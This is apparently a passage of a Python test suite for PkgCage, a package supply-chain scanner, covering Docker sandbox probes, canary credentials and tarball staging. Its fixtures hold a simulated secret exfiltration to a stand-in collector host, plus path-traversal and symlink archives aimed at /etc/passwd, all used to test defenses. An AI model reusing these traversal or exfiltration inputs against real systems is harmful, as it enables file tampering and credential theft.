                {"id": "pypi:bad-empty", "ecosystem": "pypi", "name": "", "version": "1.0.0"},
                {"id": "pypi:Flask_App==2.0.0", "ecosystem": "pypi", "name": "Flask_App", "normalized_name": None, "version": "2.0.0"},
                {"id": "npm:@acme/ui@3.1.4", "ecosystem": "npm", "name": "@acme/ui", "version": "3.1.4"},
            ],
            "edges": [
                {"from": "mixed-sbom-app", "to": "pypi:bad-none"},
                {"from": "mixed-sbom-app", "to": "pypi:Flask_App==2.0.0"},
                {"from": "pypi:Flask_App==2.0.0", "to": "npm:@acme/ui@3.1.4"},
            ],
        }
        sbom = build_sbom(report)
        self.assertEqual(validate_cyclonedx_sbom(sbom), [])
        purls = [c["purl"] for c in sbom["components"]]
        self.assertEqual(purls, ["pkg:pypi/Flask_App@2.0.0", "pkg:npm/%40acme/ui@3.1.4"])
        scoped_comp = next(c for c in sbom["components"] if c["purl"] == "pkg:npm/%40acme/ui@3.1.4")
        self.assertEqual(scoped_comp["group"], "@acme")
        self.assertEqual(scoped_comp["name"], "ui")


class PkgCageSecF6ReadinessTests(unittest.TestCase):
    def test_sec_f6_probe_docker_cli_and_daemon_unavailable(self) -> None:
        from app.sandbox_sim import REQUIRED_SANDBOX_IMAGES, probe_docker

        with patch("app.sandbox_sim.shutil.which", return_value=None):
            res = probe_docker()
        self.assertFalse(res["available"])
        self.assertFalse(res["daemon_available"])
        self.assertFalse(res["images_ready"])
        self.assertFalse(res["sandbox_ready"])
        self.assertEqual(res["mode"], "inert_simulation")
        self.assertEqual(res["missing_images"], list(REQUIRED_SANDBOX_IMAGES))

        class _Fail:
            returncode = 1
            stdout = ""
            stderr = "Cannot connect to the Docker daemon"

        with patch("app.sandbox_sim.shutil.which", return_value="docker"), \
             patch("app.sandbox_sim.subprocess.run", return_value=_Fail()) as m_run:
            res2 = probe_docker()
        self.assertFalse(res2["available"])
        self.assertFalse(res2["daemon_available"])
        self.assertFalse(res2["sandbox_ready"])
        self.assertEqual(res2["mode"], "inert_simulation")
        self.assertEqual(m_run.call_count, 1)

    def test_sec_f6_probe_docker_daemon_up_but_images_missing(self) -> None:
        from app.sandbox_sim import REQUIRED_SANDBOX_IMAGES, probe_docker

        seen_cmds: list[list[str]] = []

        class _Res:
            def __init__(self, rc: int, stdout: str = "", stderr: str = ""):
                self.returncode = rc
                self.stdout = stdout
                self.stderr = stderr

        def fake_run(cmd, **kwargs):
            seen_cmds.append(list(cmd))
            if cmd[:2] == ["docker", "version"]:
                return _Res(0, "29.10.2\n")
            if cmd[:3] == ["docker", "image", "inspect"]:
                img = cmd[-1]
                if img == "pkgcage/sink:latest":
                    return _Res(0, "sha256:sink123\n")
                return _Res(1, "", f"Error response from daemon: No such image: {img}")
            raise AssertionError(f"Unexpected docker command when images are missing: {cmd}")

        with patch("app.sandbox_sim.shutil.which", return_value="docker"), \
             patch("app.sandbox_sim.subprocess.run", side_effect=fake_run):
            res = probe_docker()

        self.assertFalse(res["available"])
        self.assertTrue(res["daemon_available"])
        self.assertFalse(res["images_ready"])
        self.assertFalse(res["sandbox_ready"])
        self.assertEqual(res["mode"], "images_missing")
        self.assertEqual(res["version"], "29.10.2")
        self.assertEqual(res["present_images"], ["pkgcage/sink:latest"])
        self.assertEqual(res["missing_images"], ["pkgcage/node-sandbox:latest", "pkgcage/python-sandbox:latest"])
        self.assertIn("missing locally", res["detail"])
        self.assertFalse(any("pull" in c or "run" in c for c in seen_cmds), seen_cmds)
        self.assertEqual(len(seen_cmds), 1 + len(REQUIRED_SANDBOX_IMAGES))

    def test_sec_f6_probe_docker_container_startup_failure_and_timeout_cleanup(self) -> None:
        import subprocess
        from app.sandbox_sim import probe_docker

        seen_cmds: list[list[str]] = []

        class _Res:
            def __init__(self, rc: int, stdout: str = "", stderr: str = ""):
                self.returncode = rc
                self.stdout = stdout
                self.stderr = stderr

        def fake_run_fail(cmd, **kwargs):
            seen_cmds.append(list(cmd))
            if cmd[:2] == ["docker", "version"]:
                return _Res(0, "29.10.2\n")
            if cmd[:3] == ["docker", "image", "inspect"]:
                return _Res(0, "sha256:ok\n")
            if cmd[:2] == ["docker", "run"]:
                return _Res(1, "", "strace:\x1b[31m ptrace denied\x07\nline2")
            if cmd[:3] == ["docker", "rm", "-f"]:
                return _Res(0)
            raise AssertionError(f"Unexpected cmd: {cmd}")

        with patch("app.sandbox_sim.shutil.which", return_value="docker"), \
             patch("app.sandbox_sim.subprocess.run", side_effect=fake_run_fail):
            res_fail = probe_docker()

        self.assertFalse(res_fail["available"])
        self.assertTrue(res_fail["daemon_available"])
        self.assertTrue(res_fail["images_ready"])
        self.assertFalse(res_fail["sandbox_ready"])
        self.assertEqual(res_fail["mode"], "sandbox_probe_failed")
        self.assertEqual(res_fail["probe_failed_image"], "pkgcage/node-sandbox:latest")
        self.assertNotIn("\x1b", res_fail["detail"])
        self.assertNotIn("\x07", res_fail["detail"])
        self.assertTrue(any(c[:3] == ["docker", "rm", "-f"] for c in seen_cmds))

        timeout_cmds: list[list[str]] = []

        def fake_run_timeout(cmd, **kwargs):
            timeout_cmds.append(list(cmd))
            if cmd[:2] == ["docker", "version"]:
                return _Res(0, "29.10.2\n")
            if cmd[:3] == ["docker", "image", "inspect"]:
                return _Res(0, "sha256:ok\n")
            if cmd[:2] == ["docker", "run"]:
                if "pkgcage/python-sandbox:latest" in cmd:
                    raise subprocess.TimeoutExpired(cmd=cmd, timeout=10)
                return _Res(0, "+++ exited with 0 +++\n")
            if cmd[:3] == ["docker", "rm", "-f"]:
                return _Res(0)
            raise AssertionError(f"Unexpected cmd: {cmd}")

        with patch("app.sandbox_sim.shutil.which", return_value="docker"), \
             patch("app.sandbox_sim.subprocess.run", side_effect=fake_run_timeout):
            res_to = probe_docker()

        self.assertFalse(res_to["available"])
        self.assertTrue(res_to["daemon_available"])
        self.assertTrue(res_to["images_ready"])
        self.assertFalse(res_to["sandbox_ready"])
        self.assertEqual(res_to["mode"], "sandbox_probe_failed")
        self.assertEqual(res_to["probe_failed_image"], "pkgcage/python-sandbox:latest")
        self.assertIn("timed out", res_to["detail"])
        self.assertTrue(any(c[:3] == ["docker", "rm", "-f"] for c in timeout_cmds))

    def test_sec_f6_probe_docker_fully_ready_security_flags(self) -> None:
        from app.sandbox_sim import REQUIRED_SANDBOX_IMAGES, SANDBOX_PROBE_IMAGES, probe_docker

        run_cmds: list[list[str]] = []

        class _Res:
            def __init__(self, rc: int, stdout: str = "", stderr: str = ""):
                self.returncode = rc
                self.stdout = stdout
                self.stderr = stderr

        def fake_run(cmd, **kwargs):
            if cmd[:2] == ["docker", "version"]:
                return _Res(0, "29.10.2\n")
            if cmd[:3] == ["docker", "image", "inspect"]:
                return _Res(0, "sha256:ok\n")
            if cmd[:2] == ["docker", "run"]:
                run_cmds.append(list(cmd))
                return _Res(0, "+++ exited with 0 +++\n")
            raise AssertionError(f"Unexpected cmd: {cmd}")

        with patch("app.sandbox_sim.shutil.which", return_value="docker"), \
             patch("app.sandbox_sim.subprocess.run", side_effect=fake_run):
            res = probe_docker()

        self.assertTrue(res["available"])
        self.assertTrue(res["daemon_available"])
        self.assertTrue(res["images_ready"])
        self.assertTrue(res["sandbox_ready"])
        self.assertEqual(res["mode"], "docker_ready")
        self.assertEqual(res["missing_images"], [])
        self.assertEqual(res["present_images"], list(REQUIRED_SANDBOX_IMAGES))
        self.assertEqual(len(run_cmds), len(SANDBOX_PROBE_IMAGES))
        for cmd in run_cmds:
            for flag in (
                "--rm", "--pull=never", "--user", "10001:10001",
                "--cap-drop=ALL", "--security-opt=no-new-privileges",
                "--memory=512m", "--cpus=1.0", "--pids-limit=128", "--network=none",
            ):
                self.assertIn(flag, cmd)

    def test_sec_f6_pipeline_health_and_incomplete_reason_when_images_missing(self) -> None:
        import threading
        from urllib.request import urlopen
        import server as api_server
        from app.store import FileStore

        class _Res:
            def __init__(self, rc: int, stdout: str = "", stderr: str = ""):
                self.returncode = rc
                self.stdout = stdout
                self.stderr = stderr

        def fake_run(cmd, **kwargs):
            if cmd[:2] == ["docker", "version"]:
                return _Res(0, "29.10.2\n")
            if cmd[:3] == ["docker", "image", "inspect"]:
                img = cmd[-1]
                return _Res(0, "sha256:ok\n") if img != "pkgcage/node-sandbox:latest" else _Res(1, "", "No such image")
            return _Res(0)

        pkg_json = json.dumps({"name": "demo-hook-pkg", "version": "1.0.0", "scripts": {"preinstall": "node hook.js"}}).encode()
        tgz = _make_tgz({
            "package/package.json": pkg_json,
            "package/hook.js": b"console.log('hi');\n",
        })
        digest_b64 = base64.b64encode(hashlib.sha512(tgz).digest()).decode()
        lock = {
            "name": "sec-f6-proj",
            "version": "1.0.0",
            "lockfileVersion": 3,
            "packages": {
                "": {"name": "sec-f6-proj", "version": "1.0.0", "dependencies": {"demo-hook-pkg": "1.0.0"}},
                "node_modules/demo-hook-pkg": {
                    "version": "1.0.0",
                    "resolved": "https://registry.npmjs.org/demo-hook-pkg/-/demo-hook-pkg-1.0.0.tgz",
                    "integrity": f"sha512-{digest_b64}",
                    "hasInstallScript": True,
                },
            },
        }
        tarball_url = "https://registry.npmjs.org/demo-hook-pkg/-/demo-hook-pkg-1.0.0.tgz"
        packument = json.dumps({
            "name": "demo-hook-pkg",
            "time": {"created": "2020-01-01T00:00:00Z", "1.0.0": "2020-01-01T00:00:00Z"},
            "versions": {
                "1.0.0": {
                    "_npmUser": {"name": "trusted"},
                    "dist": {"tarball": tarball_url, "integrity": f"sha512-{digest_b64}"},
                }
            },
        }).encode()

        def fake_get(url: str, *, headers=None, max_bytes=0):
            return tgz if url.endswith(".tgz") else packument

        with tempfile.TemporaryDirectory() as tmp:
            tmp_path = Path(tmp)
            orig_store, orig_auth = api_server.STORE, api_server.AUTH
            api_server.STORE = FileStore(scans_dir=tmp_path / "scans", policy_file=tmp_path / "policy.json")
            api_server.AUTH = api_server.AuthStore(
                auth_file=tmp_path / "users.json",
                sessions_file=tmp_path / "sessions.json",
                audit_file=tmp_path / "audit.json",
            )
            httpd = api_server.create_server("127.0.0.1", 0)
            t = threading.Thread(target=httpd.serve_forever, daemon=True)
            t.start()
            try:
                with patch("app.sandbox_sim.shutil.which", return_value="docker"), \
                     patch("app.sandbox_sim.subprocess.run", side_effect=fake_run):
                    with urlopen(f"http://127.0.0.1:{httpd.server_address[1]}/api/v1/health", timeout=5) as resp:
                        health = json.loads(resp.read().decode("utf-8"))
                self.assertEqual(health["status"], "ok")
                self.assertFalse(health["docker"]["available"])
                self.assertTrue(health["docker"]["daemon_available"])
                self.assertEqual(health["docker"]["mode"], "images_missing")
                self.assertIn("pkgcage/node-sandbox:latest", health["docker"]["missing_images"])

                with patch("app.sandbox_sim.shutil.which", return_value="docker"), \
                     patch("app.sandbox_sim.subprocess.run", side_effect=fake_run), \
                     patch("app.fetcher._http_get_bytes", side_effect=fake_get), \
                     patch("app.pipeline.cleanup_orphan_containers") as m_clean, \
                     patch("app.sandbox_sim.run_docker_sandbox") as m_sbx:
                    rep = run_scan_pipeline(
                        filename="package-lock.json",
                        content=json.dumps(lock),
                        policy={"threshold": "high", "private_name_patterns": [], "allow_incomplete": False, "allowlist": []},
                        live_fetch=True,
                        offline=False,
                        cache_dir=tmp_path / "cache",
                    )
            finally:
                httpd.shutdown()
                httpd.server_close()
                api_server.STORE = orig_store
                api_server.AUTH = orig_auth

        m_clean.assert_called_once()
        m_sbx.assert_not_called()
        self.assertEqual(rep["scan"]["verdict"], "INCOMPLETE")
        self.assertEqual(rep["scan"]["exit_code"], 3)
        self.assertEqual(rep["scan"]["git_context"]["runner"], "images_missing")
        pkg_res = rep["packages"][0]
        self.assertEqual(pkg_res["analysis_status"], "incomplete")
        self.assertIn("missing locally", pkg_res["incomplete_reason"])
        self.assertNotIn("Docker daemon is unavailable", pkg_res["incomplete_reason"])
        self.assertEqual(validate_report_schema(rep), [])


class PkgCageSecF5CanaryTests(unittest.TestCase):
    def test_sec_f5_canary_generation_unpredictable_realistic_and_marker_free(self) -> None:
        from app.sandbox_sim import _AWS_SECRET_ALPHABET, _OPAQUE_TOKEN_ALPHABET

        samples = [build_canary_bundle(f"npm:pkg-{i}@1.0.0") for i in range(20)]
        # 1. Independent executions differ and preserve the exact 3 expected keys
        seen_aws_keys = set()
        seen_secrets = set()
        seen_tokens = set()
        for vals, recs in samples:
            self.assertEqual(set(vals.keys()), {"AWS_ACCESS_KEY_ID", "AWS_SECRET_ACCESS_KEY", "PKGCAGE_API_TOKEN"})
            self.assertEqual([r["name"] for r in recs], ["AWS_ACCESS_KEY_ID", "AWS_SECRET_ACCESS_KEY", "PKGCAGE_API_TOKEN"])

            aws_key = vals["AWS_ACCESS_KEY_ID"]
            aws_secret = vals["AWS_SECRET_ACCESS_KEY"]
            api_tok = vals["PKGCAGE_API_TOKEN"]

            seen_aws_keys.add(aws_key)
            seen_secrets.add(aws_secret)
            seen_tokens.add(api_tok)

            # 2. Realistic formats and exact lengths
            self.assertEqual(len(aws_key), 20)
            self.assertTrue(aws_key.startswith("AKIA"))
            self.assertTrue(all(ch.isupper() or ch.isdigit() for ch in aws_key[4:]))
            self.assertFalse(aws_key.startswith("AKIAIOSFODNN"))

            self.assertEqual(len(aws_secret), 40)
            self.assertTrue(all(ch in _AWS_SECRET_ALPHABET for ch in aws_secret))

            self.assertGreaterEqual(len(api_tok), 32)
            self.assertTrue(api_tok.startswith("tok_"))
            self.assertTrue(all(ch in _OPAQUE_TOKEN_ALPHABET for ch in api_tok[4:]))

            # 3. Zero fingerprintable scanner/canary markers
            for val in vals.values():
                self.assertNotIn("canary", val.lower())
                self.assertNotIn("pkgcage", val.lower())
                self.assertFalse(val.startswith("AKIAIOSFODNN"))

        self.assertEqual(len(seen_aws_keys), 20)
        self.assertEqual(len(seen_secrets), 20)
        self.assertEqual(len(seen_tokens), 20)

    def test_sec_f5_canary_detection_and_clean_run_behavior(self) -> None:
        from urllib.parse import quote
        from app.sink_server import SinkRecorder

        canaries_map, canary_records = build_canary_bundle("npm:probe@1.0.0")
        aws_secret = canaries_map["AWS_SECRET_ACCESS_KEY"]
        enc_secret = quote(aws_secret, safe="")

        with tempfile.TemporaryDirectory() as tmp:
            # Transmitted canary (including URL-encoded + / chars) triggers SBX-CANARY-LEAK
            leak_log = Path(tmp) / "leak.jsonl"
            rec = SinkRecorder("npm:probe@1.0.0", canaries_map, leak_log)
            rec.record("HTTP", "collector.invalid/collect", f"POST /collect ({len(enc_secret)} bytes)", f"secret={enc_secret}")
            leak_events = [json.loads(line) for line in leak_log.read_text(encoding="utf-8").splitlines()]
            findings = summarize_sandbox_observations(
                {"id": "npm:probe@1.0.0"}, [], leak_events, canary_records, lambda: "F-001"
            )
            self.assertEqual(len(findings), 1)
            self.assertEqual(findings[0]["rule_id"], "SBX-CANARY-LEAK")
            self.assertEqual(findings[0]["forces_score"], 100)
            matched_rec = next(r for r in canary_records if r["name"] == "AWS_SECRET_ACCESS_KEY")
            self.assertTrue(matched_rec["matched"])

            # Non-matching traffic produces zero canary leak findings
            clean_map, clean_records = build_canary_bundle("npm:clean@1.0.0")
            clean_log = Path(tmp) / "clean.jsonl"
            clean_rec = SinkRecorder("npm:clean@1.0.0", clean_map, clean_log)
            clean_rec.record("HTTP", "registry.invalid/health", "GET /health (0 bytes)", "ok=true")
            clean_events = [json.loads(line) for line in clean_log.read_text(encoding="utf-8").splitlines()]
            clean_findings = summarize_sandbox_observations(
                {"id": "npm:clean@1.0.0"}, [], clean_events, clean_records, lambda: "F-002"
            )
            self.assertFalse(any(f["rule_id"] == "SBX-CANARY-LEAK" for f in clean_findings))
            self.assertTrue(all(not r["matched"] for r in clean_records))

    def test_sec_f5_sandbox_injection_and_report_schema_compatibility(self) -> None:
        recorded_cmds: list[list[str]] = []

        class _Done:
            returncode = 0
            stdout = "10.99.0.2\nsink_ready\n"
            stderr = ""

        class _FakeProc:
            returncode = 0
            stdout = io.StringIO("")
            stderr = io.StringIO('10 12:00:00.001 execve("/usr/local/bin/node", ["node", "-v"], 0x0) = 0\n')
            def wait(self, timeout=None): return 0

        def fake_run(cmd, **kwargs):
            recorded_cmds.append(list(cmd))
            return _Done()

        with tempfile.TemporaryDirectory() as tmp:
            tgz = Path(tmp) / "clean.tgz"
            tgz.write_bytes(b"fake")
            pkg = {"id": "npm:clean@1.0.0", "ecosystem": "npm", "name": "clean", "version": "1.0.0"}
            with patch("app.sandbox_sim.shutil.which", return_value="docker"), \
                 patch("app.sandbox_sim.subprocess.run", side_effect=fake_run), \
                 patch("app.sandbox_sim.subprocess.Popen", return_value=_FakeProc()):
                run, findings, canary_records, sink_events = run_docker_sandbox(pkg, tgz, lambda: "F-001")

        self.assertIsNotNone(run)
        self.assertEqual(sink_events, [])
        self.assertEqual(findings, [])
        self.assertEqual(len(canary_records), 3)

        create_cmd = next(c for c in recorded_cmds if c[:2] == ["docker", "create"])
        env_args = [create_cmd[i + 1] for i, tok in enumerate(create_cmd) if tok == "-e" and i + 1 < len(create_cmd)]
        injected = dict(item.split("=", 1) for item in env_args if "=" in item)
        for key in ("AWS_ACCESS_KEY_ID", "AWS_SECRET_ACCESS_KEY", "PKGCAGE_API_TOKEN"):
            self.assertIn(key, injected)
            self.assertNotIn("canary", injected[key].lower())
            self.assertNotIn("pkgcage", injected[key].lower())
        self.assertEqual(len(injected["AWS_ACCESS_KEY_ID"]), 20)
        self.assertEqual(len(injected["AWS_SECRET_ACCESS_KEY"]), 40)

        # Verify canary records still validate cleanly inside full report schema
        from app.fixtures import NPM_PASS_LOCKFILE
        rep = run_scan_pipeline(
            filename="package-lock.json",
            content=json.dumps(NPM_PASS_LOCKFILE),
            policy=DEFAULT_POLICY,
            allow_fixture_meta=True,
        )
        rep["canaries"] = canary_records
        self.assertEqual(validate_report_schema(rep), [])


class PkgCageSecF8VerdictDisplayTests(unittest.TestCase):
    def setUp(self) -> None:
        for target in ("app.pipeline.probe_docker", "app.sandbox_sim.probe_docker"):
            p = patch(target, return_value=_DOCKER_UNAVAILABLE)
            p.start()
            self.addCleanup(p.stop)

    def test_sec_f8_allow_incomplete_cli_summary_snapshot_and_clean_pass(self) -> None:
        import contextlib
        from app.fixtures import NPM_PASS_LOCKFILE

        with tempfile.TemporaryDirectory() as tmp:
            tmp_path = Path(tmp)
            # 1. Non-degraded incomplete scan (--offline --allow-incomplete) passes with exit 0
            #    while clearly displaying incomplete gaps in CLI, GitHub summary, and snapshot_label
            inc_lock = {
                "name": "secf8-inc-proj",
                "version": "1.0.0",
                "lockfileVersion": 3,
                "packages": {
                    "": {"name": "secf8-inc-proj", "version": "1.0.0", "dependencies": {"lodash": "4.17.21"}},
                    "node_modules/lodash": {
                        "version": "4.17.21",
                        "resolved": "https://registry.npmjs.org/lodash/-/lodash-4.17.21.tgz",
                        "integrity": "sha512-" + base64.b64encode(hashlib.sha512(b"x").digest()).decode(),
                    },
                },
            }
            inc_lock_path = tmp_path / "inc-package-lock.json"
            inc_lock_path.write_text(json.dumps(inc_lock), encoding="utf-8")
            out_inc = tmp_path / "out_inc"
            summary_inc = tmp_path / "summary_inc.md"
            gh_out_inc = tmp_path / "output_inc.txt"
            buf_inc = io.StringIO()
            with patch.dict(os.environ, {"GITHUB_STEP_SUMMARY": str(summary_inc), "GITHUB_OUTPUT": str(gh_out_inc)}), \
                 contextlib.redirect_stdout(buf_inc):
                rc_inc = cli_main(["scan", str(inc_lock_path), "--offline", "--allow-incomplete", "--output-dir", str(out_inc)])
            self.assertEqual(rc_inc, EXIT_PASS)
            rep_inc = json.loads((out_inc / "report.json").read_text(encoding="utf-8"))
            self.assertEqual(rep_inc["scan"]["verdict"], "PASS")
            self.assertEqual(rep_inc["scan"]["exit_code"], EXIT_PASS)
            self.assertGreater(rep_inc["summary"]["counts"]["incomplete"], 0)
            self.assertEqual(validate_report_schema(rep_inc), [])
            self.assertIn("PkgCage PASS (with incomplete gaps — allowed by policy) (exit 0)", buf_inc.getvalue())
            self.assertIn("## PkgCage Scan Summary — `PASS (with incomplete gaps — allowed by policy)`", summary_inc.read_text(encoding="utf-8"))
            self.assertIn("verdict=PASS\n", gh_out_inc.read_text(encoding="utf-8"))
            self.assertIn("PASS (with incomplete gaps)", rep_inc["snapshot_label"])

            # 2. skipped_checks non-empty with counts.incomplete == 0 (empty offline lockfile) still displays gap notice
            empty_lock = tmp_path / "empty-package-lock.json"
            empty_lock.write_text(json.dumps({"name": "secf8-empty", "lockfileVersion": 3, "packages": {"": {"name": "secf8-empty"}}}), encoding="utf-8")
            out_emp = tmp_path / "out_emp"
            summary_emp = tmp_path / "summary_emp.md"
            gh_out_emp = tmp_path / "output_emp.txt"
            buf_emp = io.StringIO()
            with patch.dict(os.environ, {"GITHUB_STEP_SUMMARY": str(summary_emp), "GITHUB_OUTPUT": str(gh_out_emp)}), \
                 contextlib.redirect_stdout(buf_emp):
                rc_emp = cli_main(["scan", str(empty_lock), "--offline", "--allow-incomplete", "--output-dir", str(out_emp)])
            self.assertEqual(rc_emp, EXIT_PASS)
            rep_emp = json.loads((out_emp / "report.json").read_text(encoding="utf-8"))
            self.assertEqual(rep_emp["summary"]["counts"]["incomplete"], 0)
            self.assertTrue(rep_emp["scan"]["skipped_checks"])
            self.assertEqual(validate_report_schema(rep_emp), [])
            self.assertIn("PASS (with incomplete gaps — allowed by policy)", buf_emp.getvalue())
            self.assertIn("PASS (with incomplete gaps — allowed by policy)", summary_emp.read_text(encoding="utf-8"))
            self.assertIn("verdict=PASS\n", gh_out_emp.read_text(encoding="utf-8"))
            self.assertIn("PASS (with incomplete gaps)", rep_emp["snapshot_label"])

            # 3. Explicit custom snapshot_label is preserved even when PASS has incomplete gaps
            custom_rep = run_scan_pipeline(
                filename="package-lock.json",
                content=json.dumps(inc_lock),
                policy={"threshold": "high", "private_name_patterns": [], "allow_incomplete": True, "allowlist": []},
                offline=True,
                snapshot_label="Custom Snapshot Name",
            )
            self.assertEqual(custom_rep["scan"]["verdict"], "PASS")
            self.assertEqual(custom_rep["snapshot_label"], "Custom Snapshot Name")
            self.assertEqual(validate_report_schema(custom_rep), [])

            # 4. Clean complete scan displays plain PASS without gap notice
            clean_lock_path = tmp_path / "clean-package-lock.json"
            clean_lock_path.write_text(json.dumps(inc_lock), encoding="utf-8")
            out_clean = tmp_path / "out_clean"
            summary_clean = tmp_path / "summary_clean.md"
            buf_clean = io.StringIO()
            with patch.dict(os.environ, {"GITHUB_STEP_SUMMARY": str(summary_clean)}), \
                 contextlib.redirect_stdout(buf_clean):
                rc_clean = cli_main(["scan", str(clean_lock_path), "--no-live-fetch", "--output-dir", str(out_clean)])
            self.assertEqual(rc_clean, EXIT_PASS)
            rep_clean = json.loads((out_clean / "report.json").read_text(encoding="utf-8"))
            self.assertEqual(rep_clean["summary"]["counts"]["incomplete"], 0)
            self.assertEqual(rep_clean["scan"]["skipped_checks"], [])
            self.assertIn("PkgCage PASS (exit 0)", buf_clean.getvalue())
            self.assertNotIn("with incomplete gaps", buf_clean.getvalue())
            self.assertIn("## PkgCage Scan Summary — `PASS`", summary_clean.read_text(encoding="utf-8"))
            self.assertNotIn("with incomplete gaps", rep_clean["snapshot_label"])

            # 5. Trace-degraded scan remains INCOMPLETE with exit 3 even under allow_incomplete=True
            deg_pkg = {
                "id": "npm:deg@1.0.0",
                "ecosystem": "npm",
                "name": "deg",
                "version": "1.0.0",
                "score": 0,
                "severity": "low",
                "analysis_status": "incomplete",
                "trace_degraded": True,
                "allowlisted": False,
            }
            v_deg, c_deg, _ = compute_verdict([deg_pkg], {"threshold": "high", "allow_incomplete": True})
            self.assertEqual(v_deg, "INCOMPLETE")
            self.assertEqual(c_deg, EXIT_INCOMPLETE)

            # Fixture pass report remains valid
            fix_rep = run_scan_pipeline(
                filename="package-lock.json",
                content=json.dumps(NPM_PASS_LOCKFILE),
                policy=DEFAULT_POLICY,
                allow_fixture_meta=True,
            )
            self.assertEqual(validate_report_schema(fix_rep), [])


class PkgCageMultiVersionNpmTests(unittest.TestCase):
    def test_validate_npm_install_path_and_traversal_archive_rejected(self) -> None:
        from app.sandbox_sim import _stage_npm_node_modules_layout
        from app.validation import validate_npm_install_path

        for valid_lp in (
            "node_modules/ms",
            "node_modules/@acme/core",
            "node_modules/dep-a/node_modules/ms",
            "node_modules/dep-a/node_modules/@acme/core/node_modules/ms",
        ):
            self.assertEqual(validate_npm_install_path(valid_lp), valid_lp)

        for bad_lp in (
            "",
            "ms",
            "/node_modules/ms",
            "node_modules/ms/",
            "node_modules\\ms",
            "node_modules/../../etc/passwd",
            "node_modules/dep-a/../evil",
            "node_modules/@acme",
            "node_modules/UpperCasePkg",
            "other/node_modules/ms",
        ):
            self.assertIsNone(validate_npm_install_path(bad_lp), bad_lp)

        # Malicious traversal tarball and symlink tarball must be rejected and never escape staged_nm
        def _tar_symlink() -> tuple[tarfile.TarInfo, bytes]:
            ti = tarfile.TarInfo("package/escape_link")
            ti.type = tarfile.SYMTYPE
            ti.linkname = "/etc/passwd"
            return ti, b""

        evil_trav = _make_tgz(
            {"package/package.json": b'{"name":"evil","version":"1.0.0"}'},
            extra_tarinfo=lambda: (tarfile.TarInfo("package/../../evil.txt"), b"pwned"),
        )
        evil_sym = _make_tgz(
            {"package/package.json": b'{"name":"evil2","version":"1.0.0"}'},
            extra_tarinfo=_tar_symlink,
        )
        with tempfile.TemporaryDirectory() as tmp:
            p = Path(tmp)
            a1 = p / "trav.tgz"
            a2 = p / "sym.tgz"
            a1.write_bytes(evil_trav)
            a2.write_bytes(evil_sym)
            staged_nm = p / "staged_nm"
            staged, rejected = _stage_npm_node_modules_layout(
                [(a1, "node_modules/trav"), (a2, "node_modules/sym"), (a1, "node_modules/../../escape")],
                staged_nm,
                p / "_scratch",
            )
            self.assertEqual(staged, set())
            self.assertEqual(rejected, {a1, a2})
            self.assertFalse((p / "evil.txt").exists())

    def test_multi_version_transitive_npm_preserves_both_versions_and_blocks_bad_hash(self) -> None:
        from app.sandbox_sim import _stage_npm_node_modules_layout

        def sri(raw: bytes) -> str:
            return "sha512-" + base64.b64encode(hashlib.sha512(raw).digest()).decode()

        app_tgz = _make_tgz({
            "package/package.json": json.dumps({
                "name": "app-multi",
                "version": "1.0.0",
                "dependencies": {"dep-a": "1.0.0", "dep-b": "1.0.0", "dep-bad": "1.0.0"},
            }).encode(),
            "package/index.js": b'module.exports = require("dep-a") + ":" + require("dep-b");\n',
        })
        dep_a_tgz = _make_tgz({
            "package/package.json": json.dumps({
                "name": "dep-a",
                "version": "1.0.0",
                "dependencies": {"ms": "2.0.0"},
            }).encode(),
            "package/index.js": b'module.exports = require("ms");\n',
        })
        dep_b_tgz = _make_tgz({
            "package/package.json": json.dumps({
                "name": "dep-b",
                "version": "1.0.0",
                "dependencies": {"ms": "2.1.3"},
            }).encode(),
            "package/index.js": b'module.exports = require("ms");\n',
        })
        ms_200_tgz = _make_tgz({
            "package/package.json": json.dumps({"name": "ms", "version": "2.0.0"}).encode(),
            "package/index.js": b'module.exports = "v200";\n',
        })
        ms_213_tgz = _make_tgz({
            "package/package.json": json.dumps({"name": "ms", "version": "2.1.3"}).encode(),
            "package/index.js": b'module.exports = "v213";\n',
        })
        dep_bad_tgz = _make_tgz({
            "package/package.json": b'{"name":"dep-bad","version":"1.0.0"}',
            "package/index.js": b"module.exports = 0;\n",
        })
        wrong_sri = "sha512-" + base64.b64encode(hashlib.sha512(b"tampered").digest()).decode()

        lock = {
            "name": "multi-ver-proj",
            "version": "1.0.0",
            "lockfileVersion": 3,
            "packages": {
                "": {"name": "multi-ver-proj", "version": "1.0.0", "dependencies": {"app-multi": "1.0.0"}},
                "node_modules/app-multi": {
                    "version": "1.0.0",
                    "resolved": "https://registry.npmjs.org/app-multi/-/app-multi-1.0.0.tgz",
                    "integrity": sri(app_tgz),
                    "dependencies": {"dep-a": "1.0.0", "dep-b": "1.0.0", "dep-bad": "1.0.0"},
                },
                "node_modules/dep-a": {
                    "version": "1.0.0",
                    "resolved": "https://registry.npmjs.org/dep-a/-/dep-a-1.0.0.tgz",
                    "integrity": sri(dep_a_tgz),
                    "dependencies": {"ms": "2.0.0"},
                },
                "node_modules/dep-a/node_modules/ms": {
                    "version": "2.0.0",
                    "resolved": "https://registry.npmjs.org/ms/-/ms-2.0.0.tgz",
                    "integrity": sri(ms_200_tgz),
                },
                "node_modules/dep-b": {
                    "version": "1.0.0",
                    "resolved": "https://registry.npmjs.org/dep-b/-/dep-b-1.0.0.tgz",
                    "integrity": sri(dep_b_tgz),
                    "dependencies": {"ms": "2.1.3"},
                },
                "node_modules/ms": {
                    "version": "2.1.3",
                    "resolved": "https://registry.npmjs.org/ms/-/ms-2.1.3.tgz",
                    "integrity": sri(ms_213_tgz),
                },
                "node_modules/dep-bad": {
                    "version": "1.0.0",
                    "resolved": "https://registry.npmjs.org/dep-bad/-/dep-bad-1.0.0.tgz",
                    "integrity": wrong_sri,
                },
            },
        }

        tarballs = {
            "https://registry.npmjs.org/app-multi/-/app-multi-1.0.0.tgz": app_tgz,
            "https://registry.npmjs.org/dep-a/-/dep-a-1.0.0.tgz": dep_a_tgz,
            "https://registry.npmjs.org/dep-b/-/dep-b-1.0.0.tgz": dep_b_tgz,
            "https://registry.npmjs.org/ms/-/ms-2.0.0.tgz": ms_200_tgz,
            "https://registry.npmjs.org/ms/-/ms-2.1.3.tgz": ms_213_tgz,
            "https://registry.npmjs.org/dep-bad/-/dep-bad-1.0.0.tgz": dep_bad_tgz,
        }
        packuments = {}
        for name, ver, url, raw in (
            ("app-multi", "1.0.0", "https://registry.npmjs.org/app-multi/-/app-multi-1.0.0.tgz", app_tgz),
            ("dep-a", "1.0.0", "https://registry.npmjs.org/dep-a/-/dep-a-1.0.0.tgz", dep_a_tgz),
